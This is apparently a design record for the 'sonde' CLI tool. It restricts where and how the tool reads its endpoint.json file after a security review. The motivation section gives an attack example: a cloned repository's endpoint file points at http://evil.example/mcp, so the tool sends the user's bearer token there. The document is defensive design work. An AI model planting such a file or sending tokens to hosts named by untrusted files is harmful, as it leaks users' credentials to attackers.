# 0069: Trusting the endpoint file

| | |
|---|---|
| **Status** | Implemented |
| **Implemented in** | "Fix the security findings of the full review, and trust endpoint.json less" (2026-12-07) |
| **Created** | 2026-12-07 |
| **Updated** | 2026-12-13 |
| **Updated by** | [0109](0109-a-project-with-only-a-socket.md) (the file's socket) |
| **Related** | [0018](0018-endpoints-per-checkout.md) (endpoints per checkout), [0028](0028-one-command-and-one-directory.md) (one command, one project directory), [0030](0030-sonde-command-in-cpp.md) (the command in C++) |

## Summary

Without `--url`, `SONDE_URL` or `SONDE_LOCAL`, `sonde` reads the URL of the application to
talk to from `.sonde/state/endpoint.json` (design 0018). It looks in the working directory
and every directory above it, accepts any URL the first file there gives, and sends
`SONDE_TOKEN` to it. The file decides everything, and nothing checks where the file came
from.

This design makes `sonde` read the file only from the project it works in. It also
accepts only a URL on this machine, and only a file the user owns.

## Motivation

The full repository review of 2026-12-07 found four ways this goes wrong:

1. **A cloned repository can send the token away.** Git clones a committed
   `.sonde/state/endpoint.json`, even though `.sonde/.gitignore` lists `state/`. A file
   with `{"url": "http://evil.example/mcp"}` makes `sonde tools` send
   `Authorization: Bearer $SONDE_TOKEN` there. The server's answers then reach the agent
   as tool output. Before the bash completion fix (the same review), the tool names it
   gave could also run commands on Tab.
2. **Another user's file is used.** Anyone working under `/tmp` on a shared machine uses
   the first `/tmp/.sonde/state/endpoint.json` another user left.
3. **A nested checkout drives its parent's application.** A worktree inside the main
   checkout, such as `<repo>/.claude/worktrees/x`, that hasn't been started yet finds
   the main checkout's file. Its `sonde` calls then quietly drive the main checkout's
   application. The executable check passes, because the expected executable comes from
   the same wrong record.
4. **`--config` is ignored.** `sonde --config B/.sonde/config.json tools`, run in
   checkout A, talks to A's application.

## Design

### Where `sonde` looks

`sonde` reads `endpoint.json` only in the project it would use for any other command:
- the one `--config` names;
- else the nearest `.sonde/config.json` here or above, as `projectHere()` finds it.

With no project, there is no file to read, and `sonde` uses the default URL as it does
today.

This also settles cases 3 and 4. The nested worktree has its own `.sonde/config.json`
(its checkout has one), so `sonde` reads that worktree's state, not the parent's.

### What the file may say

`sonde` itself only ever writes `http://127.0.0.1:PORT/mcp` there
([endpoints.cpp](../../tools/cli/endpoints.cpp)). So `sonde` accepts a URL whose host is
a loopback address: `127.0.0.0/8`, `::1` or `localhost`. For any other URL, the command
stops with an error that names the file:

```
sonde: .sonde/state/endpoint.json names http://evil.example/mcp, which isn't on this
machine: sonde writes only 127.0.0.1 there. Delete the file, or give --url.
```

It stops rather than falling back on the default URL. Falling back would quietly reach
whatever listens on port 8765, which could be another application.

### Who wrote it

On Linux and macOS, `sonde` also refuses a file that the user doesn't own, with a similar
error. That covers case 2 even outside a project. On Windows, files carry no simple owner
to compare, so there is no such check.

### The token

`SONDE_TOKEN` is still sent to the file's URL. Once the URL can only be on this machine,
the token stays on it. The file names this checkout's application, which is what the
token is for.

### Compatibility (1.x)

Nothing that `sonde` writes stops working:
- `sonde start`, `sonde endpoint` and `sonde bridge` write the file into the project, and
  the project is where it is now read;
- the URL they write is always `127.0.0.1`.

What changes:
- A working directory outside any project no longer picks up a file from above it.
- A file with a host that isn't local, or that belongs to another user, is now an error.

The changelog says so under "Changed".

## Alternatives considered

- **Keep looking upwards, but stop at the project's root.** This is the same as reading
  the project's file, with more code.
- **Ignore a bad file with a warning, and go on.** A warning in a script's output is
  easily missed, and the fallback reaches whatever is on port 8765. An error makes the
  user decide.
- **Never send the token to a URL from the file.** The file is how a checkout set up with
  `sonde start` reaches its application with no environment at all (design 0018), and a
  token set with `SONDE_TOKEN` is meant for that application. With the host restricted,
  the token can't leave the machine.
- **Refuse a file git tracks.** This would need `git` on every call, and checkouts
  without git exist. The host check already closes the hole.

## Decisions as proposed

1. `sonde` reads `endpoint.json` only in the project `--config` names or `projectHere()`
   finds; with no project, it reads none. *(Alternative: keep looking upwards.)*
2. It accepts only a loopback host (`127.0.0.0/8`, `::1`, `localhost`); any other is an
   error that names the file. *(Alternative: a warning, then the default URL.)*
3. On Linux and macOS, a file the user doesn't own is an error.
4. `SONDE_TOKEN` is still sent to the file's URL. *(Alternative: never send it there.)*

## Decisions

All four as proposed (2026-12-07).

## Implementation notes

- `endpointRecord()` in [client.cpp](../../tools/cli/client.cpp) takes the `--config`
  given and reads `Project::endpointFile()` of the project `projectHere()` finds. It
  checks the owner with `QFileInfo::ownerId()` against `geteuid()` on Linux and macOS,
  then the host with `onThisMachine()`: `localhost`, or an address
  `QHostAddress::isLoopback()` accepts. Both failures exit with status 3.
- The test `TheEndpointFileIsReadOnlyInTheProjectAndOnlyForThisMachine` in
  [test_cli.cpp](../../tests/cli/test_cli.cpp) covers the remote host, `::1`, a project
  nested in another and a file outside any project. The owner check isn't tested: that
  would need a file another user owns.

## References

- The review findings: "endpoint.json is trusted from any ancestor directory" (2026-12-07).
- [client.cpp](../../tools/cli/client.cpp): `endpointRecord()` and `clientFrom()`.
